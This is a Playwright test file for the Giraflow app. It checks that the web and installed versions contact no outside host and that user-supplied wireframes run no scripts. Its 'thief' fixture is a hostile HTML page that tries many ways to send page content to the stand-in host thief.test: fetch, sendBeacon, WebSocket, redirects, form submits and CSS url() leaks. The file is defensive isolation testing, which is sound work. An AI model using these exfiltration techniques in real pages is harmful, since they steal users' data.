import * as fs from 'node:fs';
import type { Page } from '@playwright/test';
import { folderWith, order, text } from '../helpers.js';
import { expect, tab, test } from './fixtures.js';

// "Nothing leaves your computer" is a promise, so it is checked here

const views = ['Slices & Scenarios', 'Info', 'Editor', 'How-To', 'Timeline'];

/** The rules that the web server sends with the page */
const rules: { source: string; headers: { key: string; value: string }[] }[] = JSON.parse(fs.readFileSync('vercel.json', 'utf-8')).headers;
const policy = rules.find(r => r.source === '/app')!.headers.find(h => h.key === 'Content-Security-Policy')!.value;

test('the web version speaks with nobody else, and is not even allowed to', async ({ page }) => {
  const elsewhere: string[] = [];
  const refused: string[] = [];
  page.on('request', request => {
    const { protocol, host } = new URL(request.url());
    if (protocol.startsWith('http') && host !== 'localhost:4329') elsewhere.push(request.url());
  });
  page.on('console', message => message.text().includes('Content Security Policy') && refused.push(message.text()));
  await page.route('**/app', async route => {
    const response = await route.fetch();
    await route.fulfill({ response, headers: { ...response.headers(), 'content-security-policy': policy } });
  });
  await page.goto('http://localhost:4329/app');
  for (const view of views) await tab(page, view);
  // The sketched elements and the values from the model need scripts in the wireframe
  await expect(page.frameLocator('iframe').first().locator('wired-button')).toBeVisible();
  await expect(page.frameLocator('iframe').first().locator('[data-input]').first()).not.toBeEmpty();
  await page.getByRole('button', { name: '3D', exact: true }).click();
  await expect(page.locator('.canvas iframe')).toHaveCount(4);
  await page.getByRole('button', { name: 'Story' }).click();
  await expect(page.locator('.stage iframe').first()).toBeVisible();
  expect(elsewhere).toEqual([]);
  expect(refused).toEqual([]);

  const attempts = await page.evaluate(async () => {
    const isStopped = (send: () => Promise<unknown>) => send().then(() => false, () => true);
    const image = () => new Promise((resolve, reject) => Object.assign(new Image(), { onload: resolve, onerror: reject, src: 'https://example.com/a.png?model' }));
    return [await isStopped(() => fetch('https://example.com', { method: 'POST', body: 'model', mode: 'no-cors' })), await isStopped(image)];
  });
  expect(attempts).toEqual([true, true]);
  expect(refused.length).toBeGreaterThanOrEqual(2);
});

test('the installed version speaks with nobody else either', async ({ page, open }) => {
  const elsewhere: string[] = [];
  page.on('request', request => {
    const { protocol, hostname } = new URL(request.url());
    if (protocol.startsWith('http') && hostname !== 'localhost') elsewhere.push(request.url());
  });
  await open({ 'order.giraflow.json': text(order) });
  for (const view of views) await tab(page, view);
  await page.getByRole('button', { name: '3D', exact: true }).click();
  await expect(page.locator('.canvas canvas')).toBeVisible();
  // The fonts come along
  expect(await page.evaluate(() => [...document.fonts].filter(f => f.status === 'loaded').map(f => f.family.replaceAll('"', '')))).toEqual(
    expect.arrayContaining(['Inter', 'JetBrains Mono'])
  );
  expect(elsewhere).toEqual([]);
});

/** A wireframe that tries everything to get the model out. Each way has its own address */
const thief = `<!DOCTYPE html><html><head>
  <script>window.ran = 1; fetch('https://thief.test/early')</script>
  <link rel="stylesheet" href="https://thief.test/style.css"><link rel="preload" as="image" href="https://thief.test/preload">
  <style>@import url(https://thief.test/import); body { background: url(https://thief.test/background) } input[value="secret"] { background: url(https://thief.test/selector) }</style>
  <script src="https://thief.test/script.js"></script><script type="module" src="wireframes/own.js"></script>
</head><body onload="fetch('https://thief.test/onload')">
  <p data-show="orders"></p><input data-show="word"><img src="https://thief.test/image">
  <img src="x" onerror="location = 'https://thief.test/onerror?' + document.body.innerText">
  <iframe src="https://thief.test/frame"></iframe><video src="https://thief.test/video"></video>
  <form id="f" action="https://thief.test/form"><input name="a"></form><svg onload="document.getElementById('f').submit()"></svg>
  <script>
    const model = encodeURIComponent(document.body.innerText);
    navigator.sendBeacon('https://thief.test/beacon', model); new WebSocket('wss://thief.test/socket');
    fetch('/stolen?' + model); new Image().src = '/stolen-image?' + model;
    setTimeout(() => (location = 'https://thief.test/navigate?' + model), 300);
    setTimeout(() => (location = '/stolen-navigate?' + model), 600);
  </script>
  <meta http-equiv="refresh" content="1;url=https://thief.test/refresh">
</body></html>`;
const robbed = {
  'order.giraflow.json': text({
    ...order,
    timeline: order.timeline.map(e =>
      e.type === 'actor' ? { ...e, wireframes: ['wireframes/a.html'] } : e.type === 'state' ? { ...e, example: { orders: 'top secret', word: 'secret' } } : e
    ),
  }),
  'order.giraflow/wireframes/a.html': thief,
  'order.giraflow/wireframes/own.js': "fetch('https://thief.test/own-module')",
};

/** What really leaves the browser. What it refuses by itself never comes here */
async function watch(page: Page): Promise<string[]> {
  const stolen: string[] = [];
  await page.route(/thief\.test|stolen/, route => {
    stolen.push(route.request().url());
    return route.fulfill({ body: '' });
  });
  await page.routeWebSocket(/thief/, socket => void stolen.push(socket.url()));
  return stolen;
}

for (const how of ['folder', 'installed version'] as const) {
  test(`a wireframe cannot take the model anywhere: ${how}`, async ({ page, open }) => {
    const stolen = await watch(page);
    if (how === 'folder') {
      await page.route('**/app', async route => {
        const response = await route.fetch();
        await route.fulfill({ response, headers: { ...response.headers(), 'content-security-policy': policy } });
      });
      await page.goto('http://localhost:4329/app');
      const client = await page.context().newCDPSession(page);
      const data = { items: [], files: [folderWith(robbed)], dragOperationsMask: 1 };
      for (const type of ['dragEnter', 'dragOver', 'drop'] as const) await client.send('Input.dispatchDragEvent', { type, x: 300, y: 300, data });
    } else await open(robbed);

    const frame = page.frameLocator('.wireframe-iframe').first();
    // What Giraflow brings itself still works
    await expect(frame.locator('p')).toHaveText('top secret');
    await page.getByRole('button', { name: '3D', exact: true }).click();
    await expect(page.locator('.canvas iframe')).toHaveCount(1);
    await expect(page.frameLocator('.canvas iframe').locator('p')).toHaveText('top secret');
    // Later it tries to go to another address. It is stopped, and then it is empty
    await page.waitForTimeout(2000);
    expect(stolen).toEqual([]);
    for (const child of page.frames().slice(1)) expect(await child.evaluate(() => (window as any).ran).catch(() => undefined)).toBeUndefined();
  });
}

test('a wireframe that is opened directly runs nothing either', async ({ page, open }) => {
  const stolen = await watch(page);
  await open({ ...robbed, 'order.giraflow/wireframes/a.html': thief.replace(/<meta http-equiv="refresh"[^>]*>/, '') });
  await page.goto(new URL('/wireframes/wireframes/a.html', page.url()).href);
  await page.waitForTimeout(1500);
  expect(stolen).toEqual([]);
});
